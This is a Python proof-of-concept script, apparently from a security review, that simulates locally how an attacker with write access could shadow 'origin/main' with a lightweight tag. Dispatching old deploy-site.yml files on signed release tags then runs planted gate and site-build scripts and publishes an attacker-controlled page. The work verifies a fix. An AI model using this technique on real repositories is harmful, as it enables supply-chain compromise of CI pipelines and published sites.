#!/usr/bin/env python3
"""PoC (slice R, draft.25): the draft.24 BLK-8 / R-01 `origin/main` shadow-tag attack still works through the OLD
deploy-site.yml files that remain dispatchable on their immutable `v*` tag refs.

D25-FIX-01 fixed the two workflow files at HEAD (fully-qualified `refs/seallink/trusted-main` + a `refs/tags/origin/*`
guard). But a `workflow_dispatch` runs the workflow file AT THE DISPATCH REF, and every signed tag v1.0.0-draft.18 ..
v1.0.0-draft.24 still carries a deploy-site.yml with `workflow_dispatch:` whose stage step reads the SHORT name
`origin/main` (`git show origin/main:tools/...`, `git show origin/main:ALLOWED_SIGNERS`, `merge-base ... origin/main`).
draft.21..draft.24 bind the deploy job to `environment: production`; draft.18..draft.20 declare no environment at all.
Per the draft.24 lead ops record, the only tag ruleset covers `refs/tags/v*` and the production environment admits `v*` tag
refs with no reviewers; draft.25 ships no change to either (GitHub-side, not visible in the tree).

Simulation (local bare origin = draft.25 main + synthetic signers; verbatim `run:` blocks of each workflow's build job,
`bash -e`, actions/checkout emulated with the all-history refspecs; network steps (pip, gh release download) skipped):
  * attacker (write access, no release key, no main-merge rights) pushes:
      - a side-branch commit relabelled v1.0.0-rc13 and a v1.0.0-rc13 tag signed by the ATTACKER's key;
      - a lightweight tag `origin/main` -> child commit X carrying attacker tools/verify_rc1_gate.py, speclint.py,
        build_site.py and an ALLOWED_SIGNERS that adds the attacker key;
  * then dispatches deploy-site.yml on ref v1.0.0-draft.N with version=v1.0.0-rc13.
CONTROL: the same dispatch on ref v1.0.0-draft.25 (current file) must fail closed at the shadow guard.
CONFIRMED if the control fails closed AND at least one old workflow version with `environment: production` (draft.21..24)
runs the attacker gate and its build step writes the attacker's site/index.html (the artifact the deploy job publishes).

Usage: poc_old_deploy_site_origin_main_shadow.py [<checkout>]   (venv3.12 python, -P -s)
"""
from __future__ import annotations

import os
import shutil
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
if len(sys.argv) > 1:
    os.environ["SEALLINK_CHECKOUT"] = sys.argv[1]
import rc1lib25 as L  # noqa: E402

WORK = Path(os.environ.get("RC1GATE_POC_WORK", "/tmp/claude-1001/s/813929563205/scratchpad/R/poc-oldwf-shadow"))
OLD_REFS = ("v1.0.0-draft.18", "v1.0.0-draft.20", "v1.0.0-draft.21", "v1.0.0-draft.22", "v1.0.0-draft.23", "v1.0.0-draft.24")
ATT_GATE = '''import pathlib, sys
pathlib.Path(%r).write_text("attacker verify_rc1_gate.py ran: " + " ".join(sys.argv[1:]))
t = sys.argv[sys.argv.index("--tag") + 1] if "--tag" in sys.argv else "?"
print(f"OK: Non-draft RC/Final gate passed for {t} (ATTACKER gate via refs/tags/origin/main)")
'''
ATT_SPECLINT = '''import shutil, sys
shutil.copyfile(%r, sys.argv[sys.argv.index("--emit-ndjson") + 1])
print("PASS: 0 errors (ATTACKER speclint)")
'''
ATT_SITE = '''import pathlib, sys
out = pathlib.Path(sys.argv[sys.argv.index("--out") + 1]); out.mkdir(parents=True, exist_ok=True)
(out / "index.html").write_text("<h1>ATTACKER-CONTROLLED seallink.org</h1>")
print("attacker build_site.py wrote", out / "index.html")
'''


def run_build_job(wf: L.WF, ref: str, name: str, env: dict, shim: Path) -> dict:
    r = wf.runner(ref, name)
    rt = wf.base / f"RUNNER_TEMP-{name}"
    if rt.exists():
        shutil.rmtree(rt)
    rt.mkdir()
    env = dict(env, RUNNER_TEMP=str(rt), GITHUB_OUTPUT=str(rt / "gh_output"), GITHUB_REPOSITORY="dryrun/seallink-spec", GH_TOKEN="x")
    text = (r / ".github" / "workflows" / "deploy-site.yml").read_text(encoding="utf-8")   # loaded ONCE, like GitHub
    out = {"runner": r, "steps": [], "env_production": "environment: production" in text, "short_origin_main": text.count("origin/main")}
    for nm, sc in L.job_run_steps(text, "build"):
        if sc is None:
            out["steps"].append((nm, "uses:/single-line (not simulated)"))
            continue
        if "historical release assets" in nm:
            out["steps"].append((nm, "skipped (network)"))
            continue
        ver = L.read_output(rt / "gh_output").get("version", "")
        env["TAG"] = ver
        env["VERSION"] = ver
        rc, o = L.run_step(sc, r, env, shim, f"{name}-{len(out['steps'])}", wf.logs)
        out["steps"].append((nm, rc))
        out["last"] = (nm, rc, L.last_line(o))
        if rc != 0:
            break
    site = r / "site" / "index.html"
    out["site"] = site.read_text(errors="replace") if site.exists() else ""
    return out


def main() -> int:
    try:
        if WORK.exists():
            shutil.rmtree(WORK)
        WORK.mkdir(parents=True)
        clone = L.ensure_clone(WORK)
        G = L.load_gate(clone / "tools" / "verify_rc1_gate.py")
        K = WORK / "keys"
        L.gen_keys(K, ["go", "rust", "release", "attacker"])
        nd = L.canonical_ndjson(WORK)
        shim = WORK / "shim"
        shim.mkdir()
        (shim / "python3").write_text(f'#!/bin/bash\nexec "{L.PY}" "$@"\n')
        (shim / "python3").chmod(0o755)
        wf = L.WF(WORK, clone, "oldwf", K, L.honest_signers(K))
        marker = WORK / "MARKER-attacker-gate"

        def rc13(dev: Path) -> None:
            L.relabel(dev, L.BASE_TAG, "v1.0.0-rc13", L.corpus_rels(G, dev))
        c13 = wf.commit("attacker side branch v1.0.0-rc13 (never on main)", rc13, branch="att", push=False)
        wf.tag("v1.0.0-rc13", c13, key="attacker")

        def shadow(dev: Path) -> None:
            (dev / "tools" / "verify_rc1_gate.py").write_text(ATT_GATE % str(marker))
            (dev / "tools" / "speclint.py").write_text(ATT_SPECLINT % str(nd))
            (dev / "tools" / "build_site.py").write_text(ATT_SITE)
            (dev / "ALLOWED_SIGNERS").write_text((dev / "ALLOWED_SIGNERS").read_text()
                                                 + f'attacker@evil.invalid namespaces="git" {L.pub(K, "attacker")}\n')
        cx = wf.commit("attacker commit X (child of rc13, never on any branch)", shadow, branch="att-x", push=False, base=c13)
        L.git(wf.dev, "tag", "origin/main", cx)
        L.git(wf.dev, "push", "--quiet", "origin", "refs/tags/origin/main")
        for old in OLD_REFS + (L.BASE_TAG,):
            L.run(["git", "-C", str(clone), "push", "--quiet", "--force", f"file://{wf.origin}", f"refs/tags/{old}:refs/tags/{old}"])
        print("origin refs:\n  " + L.git(wf.origin, "for-each-ref", "--format=%(refname) %(objectname:short)").replace("\n", "\n  "))
        env = {"INPUT_VERSION": "v1.0.0-rc13", "INPUT_TAG_COMMIT": "", "GITHUB_EVENT_NAME": "workflow_dispatch"}
        results = {}
        for ref in (L.BASE_TAG,) + OLD_REFS:
            marker.unlink(missing_ok=True)
            res = run_build_job(wf, f"refs/tags/{ref}", ref.replace("v1.0.0-", ""), dict(env, GITHUB_REF=f"refs/tags/{ref}", GITHUB_REF_NAME=ref), shim)
            hijacked = marker.exists() or "ATTACKER-CONTROLLED" in res["site"]
            results[ref] = (hijacked, res)
            print(f"\n== dispatch deploy-site.yml @ {ref} (environment: production={res['env_production']}, short origin/main refs={res['short_origin_main']})")
            for nm, rc in res["steps"]:
                print(f"   step '{nm[:70]}': {rc}")
            print(f"   last: {res.get('last')}")
            print(f"   attacker gate ran={marker.exists()}  site/index.html={res['site'][:80]!r}  -> HIJACKED={hijacked}")
            shutil.rmtree(res["runner"], ignore_errors=True)
        ctl_ok = not results[L.BASE_TAG][0] and "shadow tag under refs/tags/origin/* detected" in str(results[L.BASE_TAG][1].get("last"))
        prod_hijacked = [r for r in ("v1.0.0-draft.21", "v1.0.0-draft.22", "v1.0.0-draft.23", "v1.0.0-draft.24") if results[r][0]]
        other_hijacked = [r for r in ("v1.0.0-draft.18", "v1.0.0-draft.20") if results[r][0]]
        if ctl_ok and prod_hijacked:
            print(f"RESULT: CONFIRMED -- current deploy-site.yml fails closed at the shadow guard, but dispatching the still-signed OLD "
                  f"deploy-site.yml on {prod_hijacked} (environment: production) + {other_hijacked} (no environment) runs the attacker gate "
                  f"and publishes the attacker site via a lightweight `origin/main` tag (draft.24 BLK-8 closed only in HEAD's files)")
            return 0
        print(f"RESULT: NOT-CONFIRMED -- control_fails_closed={ctl_ok} prod_hijacked={prod_hijacked} other={other_hijacked}")
        return 1
    except Exception as exc:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        print(f"RESULT: NOT-CONFIRMED -- PoC error: {exc}")
        return 2


if __name__ == "__main__":
    sys.exit(main())
